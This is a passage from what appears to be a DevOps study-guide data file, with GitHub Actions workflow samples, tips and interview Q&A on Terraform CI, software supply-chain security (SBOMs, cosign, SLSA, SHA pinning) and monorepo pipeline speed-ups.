    branches: [main]
    paths: ["infra/**"]

permissions:
  id-token: write
  contents: read
  pull-requests: write

concurrency: { group: tf-prod, cancel-in-progress: false }

defaults:
  run:
    working-directory: infra

jobs:
  terraform:
    runs-on: ubuntu-latest
    environment: \${{ github.event_name == 'push' && 'production' || 'plan' }}
    steps:
      - uses: actions/checkout@v7
      - uses: hashicorp/setup-terraform@v4
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: \${{ vars.TF_ROLE_ARN }}
          aws-region: eu-west-1
      - run: terraform fmt -check -recursive
      - run: terraform init -input=false
      - run: terraform validate
      - run: terraform plan -input=false -out=tfplan
      - if: github.event_name == 'push'
        run: terraform apply -input=false tfplan`
          },
          tips: [
            "A plan file can contain **sensitive values**. If you pass it between jobs as an artifact, keep retention short and access restricted.",
            "Never run `terraform apply -auto-approve` on PRs from forks or unreviewed branches; an attacker can run code through providers or `external` data sources."
          ],
          qa: [
            ["How would you run Terraform in CI/CD?", "On every PR: format check, validate, security scan and `terraform plan`, with the plan posted as a PR comment for review. On merge: `terraform apply` of the **saved plan**, behind an environment approval for production. State lives in a **remote backend with locking**, credentials come from **OIDC**, and a concurrency group prevents parallel applies."],
            ["Why apply a saved plan instead of running `terraform apply` directly?", "A fresh apply recomputes the plan, which may differ from what reviewers approved if code, state or the cloud changed. Applying the **saved plan file** guarantees you apply exactly the reviewed changes; Terraform refuses if the state is now stale."],
            ["How do you detect infrastructure drift?", "Run a scheduled `terraform plan -detailed-exitcode`. Exit code **0** means no changes, **2** means drift or pending changes, **1** means error. Alert on 2, then either fix the code or re-apply to restore the declared state."]
          ]
        }
      ]
    },
    {
      g: "Security & scale",
      items: [
        {
          id: "supply-chain", t: "Supply-chain security", level: "adv",
          tldr: "Scan code and dependencies, know what is inside each artifact (SBOM), sign it, prove how it was built (SLSA), and trust only pinned dependencies.",
          points: [
            "**SAST** scans source for bugs like injection (CodeQL, Semgrep). **SCA** finds vulnerable or badly licensed dependencies (Dependabot, Snyk, Trivy, OSV-Scanner). **DAST** attacks the running app (OWASP ZAP). Add **secret scanning** and **container/IaC scanning**.",
            "**SBOM** (Software Bill of Materials) lists every component in an artifact, in **SPDX** or **CycloneDX** format (Syft, Trivy). It lets you answer “are we affected by this CVE?” in minutes.",
            "**Signing**: Sigstore **cosign** keyless signing uses the workflow's OIDC identity to get a short-lived certificate from Fulcio and records the signature in the **Rekor** transparency log. Verify by expected identity and issuer.",
            "**SLSA** (Supply-chain Levels for Software Artifacts) build track: L1 provenance exists, L2 provenance is signed by a hosted build platform, L3 hardened, isolated builds. GitHub artifact attestations (`actions/attest`) produce signed SLSA provenance.",
            "**Pin third-party actions to a full commit SHA** (`uses: owner/action@<40-char sha> # v1.2.3`). Tags can be moved; SHAs cannot. Let Dependabot update them.",
            "Also: least-privilege tokens, protected branches with required reviews and checks, `CODEOWNERS` for workflow files, verified admission in the cluster (only signed images run)."
          ],
          table: {
            title: "Security scans in a pipeline",
            head: ["Type", "Looks at", "When", "Example tools"],
            rows: [
              ["SAST", "Source code", "Every PR", "CodeQL, Semgrep, SonarQube"],
              ["SCA", "Dependencies & licenses", "Every PR + daily", "Dependabot, Snyk, Trivy, OSV-Scanner"],
              ["Secret scanning", "Commits for keys", "Push (block) + history", "GitHub secret scanning, gitleaks"],
              ["Container / IaC scan", "Images, Terraform, K8s YAML", "Build / PR", "Trivy, Grype, Checkov"],
              ["DAST", "Running app over HTTP", "Staging, nightly", "OWASP ZAP, Burp"],
              ["SBOM + signing", "Final artifact", "Release", "Syft, cosign, actions/attest"]
            ]
          },
          code: {
            title: "Pinned actions, SBOM, signature and provenance",
            src: `permissions:
  contents: read
  packages: write
  id-token: write        # keyless signing + attestations
  attestations: write

jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      # pinned by full commit SHA; the comment keeps it readable
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: \${{ github.actor }}
          password: \${{ secrets.GITHUB_TOKEN }}
      - id: build
        uses: docker/build-push-action@v7
        with:
          push: true
          tags: ghcr.io/my-org/api:sha-\${{ github.sha }}
      - uses: anchore/sbom-action@v0
        with:
          image: ghcr.io/my-org/api@\${{ steps.build.outputs.digest }}
          format: spdx-json
      - uses: sigstore/cosign-installer@v4
      - run: cosign sign --yes ghcr.io/my-org/api@\${{ steps.build.outputs.digest }}
      - uses: actions/attest@v4
        with:
          subject-name: ghcr.io/my-org/api
          subject-digest: \${{ steps.build.outputs.digest }}
          push-to-registry: true`
          },
          tips: [
            "Sign and attest the **digest**, never a tag.",
            "Verify keyless signatures with `cosign verify --certificate-identity <workflow ref> --certificate-oidc-issuer https://token.actions.githubusercontent.com`; checking only that “some signature exists” proves little.",
            "Real incidents (e.g. the 2025 compromise of a popular changed-files action whose tags were repointed) show why tag-pinned third-party actions are risky."
          ],
          qa: [
            ["SAST vs DAST vs SCA?", "**SAST** analyses source code without running it, early in the PR, and finds things like SQL injection patterns. **DAST** tests the **running** application from outside, like an attacker, so it finds runtime and config issues but runs later. **SCA** checks **third-party dependencies** for known CVEs and license problems. A good pipeline uses all three plus secret scanning."],
            ["What is an SBOM and why do you need one?", "A **Software Bill of Materials** is a machine-readable list of every component and version inside an artifact, in SPDX or CycloneDX format. When a new CVE like Log4Shell appears, you can query SBOMs to see which services are affected instead of guessing. Many regulations and customers now ask for it."],
            ["Why pin GitHub Actions to a commit SHA?", "A tag like `@v4` is **mutable**: if the action's repo is compromised, the attacker can move the tag to malicious code and every workflow picks it up with your secrets. A full **commit SHA** is immutable. Pin third-party actions to SHAs with a version comment and let Dependabot or Renovate propose updates."],
            ["What is SLSA and how do you reach a higher level?", "**SLSA** is a framework of levels for build integrity. L1: the build produces **provenance** describing how it was built. L2: provenance is **signed** by a hosted build platform. L3: the build platform is **hardened** so builds are isolated and cannot forge provenance. On GitHub, hosted runners plus `actions/attest` (often via a reusable workflow) get you signed provenance; consumers verify it before deploying."],
            ["How does keyless signing with cosign work?", "The job uses its **OIDC token** to ask Sigstore's **Fulcio** CA for a short-lived certificate bound to the workflow identity. cosign signs the image digest with an ephemeral key, and the signature is recorded in the **Rekor** transparency log. Verifiers check the certificate identity and issuer, so there is no long-lived private key to protect."]
          ]
        },
        {
          id: "monorepo-speed", t: "Monorepo pipelines & speeding up pipelines", level: "mid",
          tldr: "Build only what changed, cache everything you can, parallelise the rest, and stop doing redundant work.",
          points: [
            "**Monorepo** problem: one commit should not rebuild 50 services. Use **change detection**: `on.push.paths` filters, `dorny/paths-filter` to set job outputs, or build tools with a dependency graph (Nx `affected`, Turborepo filters, Bazel, Pants, Gradle).",
            "Generate a **dynamic matrix** from the changed packages (`fromJSON(needs.changes.outputs.services)`) so each affected service builds in parallel.",
            "Gotcha: if a workflow is skipped by `paths` filtering, its **required status check stays pending** and blocks the PR. Prefer an always-running workflow that skips jobs internally, plus a final aggregate job as the required check.",
            "Speed-ups: dependency caching, Docker layer cache (`cache-from/to: type=gha` or registry cache), remote build cache (Nx/Turbo/Bazel), test **sharding** (`--shard=1/4` in Jest and Playwright), and splitting by timing data.",
            "Avoid waste: cancel outdated runs with `concurrency`, skip docs-only changes, run expensive suites nightly, use shallow clones (the checkout default) and smaller Docker build contexts.",
            "Hardware: larger or ARM runners, self-hosted runners with warm caches, and merge queues to test the merged result once instead of rebasing every PR."
          ],
          table: {
            title: "Where pipeline time goes and how to cut it",
            head: ["Bottleneck", "Fix"],
            rows: [
              ["Installing dependencies", "Cache package manager store; `npm ci` with lockfile"],
              ["Docker builds", "Layer ordering (deps before code), BuildKit cache, multi-stage builds"],
              ["Long test suite", "Shard across matrix jobs; run only affected tests"],
              ["Everything rebuilt in monorepo", "Change detection + task graph + remote cache"],
              ["Queues of outdated runs", "`concurrency` with `cancel-in-progress`"],
              ["Rebase-and-retest churn", "Merge queue"]
            ]
          },
          code: {
            title: "Change detection + dynamic matrix + sharding",
            src: `jobs:
  changes:
    runs-on: ubuntu-latest
    permissions: { contents: read, pull-requests: read }
    outputs:
      services: \${{ steps.filter.outputs.changes }}
    steps:
      - uses: actions/checkout@v7
      - id: filter
        uses: dorny/paths-filter@v4
        with:
          filters: |
            api: ['services/api/**', 'libs/shared/**']
            web: ['services/web/**', 'libs/shared/**']

  test:
    needs: changes
    if: needs.changes.outputs.services != '[]'
    runs-on: ubuntu-latest
    strategy:
      matrix:
        service: \${{ fromJSON(needs.changes.outputs.services) }}
        shard: [1, 2, 3]
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with: { node-version: 24, cache: npm }
      - run: npm ci
      - run: npx jest --shard=\${{ matrix.shard }}/3
        working-directory: services/\${{ matrix.service }}

  ci-ok:                       # the single required status check
    needs: [changes, test]
    if: always()
    runs-on: ubuntu-latest
    steps:
      - run: |
          [[ "\${{ needs.test.result }}" =~ ^(success|skipped)$ ]] || exit 1`
          },
          tips: [
            "Measure before optimising: look at per-step timings and find the critical path of the job graph.",
            "Shared library changes must trigger all dependants; path filters that list only the service folder miss this."
          ],
          qa: [
            ["How do you design CI for a monorepo with many services?", "Detect what changed and build only **affected** projects using the dependency graph (Nx, Turborepo, Bazel, or path filters that include shared libs). Generate a **dynamic matrix** of affected services, use a **remote cache** so unchanged tasks are restored, and expose one aggregate job as the required check so skipped jobs do not block merges."],
            ["Your pipeline takes 40 minutes. How do you speed it up?", "First **profile** which steps are on the critical path. Then: cache dependencies and Docker layers, run independent jobs in parallel, **shard** tests across runners, run only affected tests, move slow suites (full E2E, DAST) to nightly or post-merge, cancel superseded runs, and use larger runners where CPU-bound. Aim for under 10 minutes of PR feedback."],
            ["Why can path filters block merges?", "If a required check comes from a workflow that was **skipped** by `paths`, GitHub never reports a result, so the check stays **pending** and the PR cannot merge. Fix it by always running the workflow and skipping jobs internally, with an aggregate job (`if: always()`) that reports success when tests passed or were skipped."]
          ]
        }
      ]
    }
  ]
});
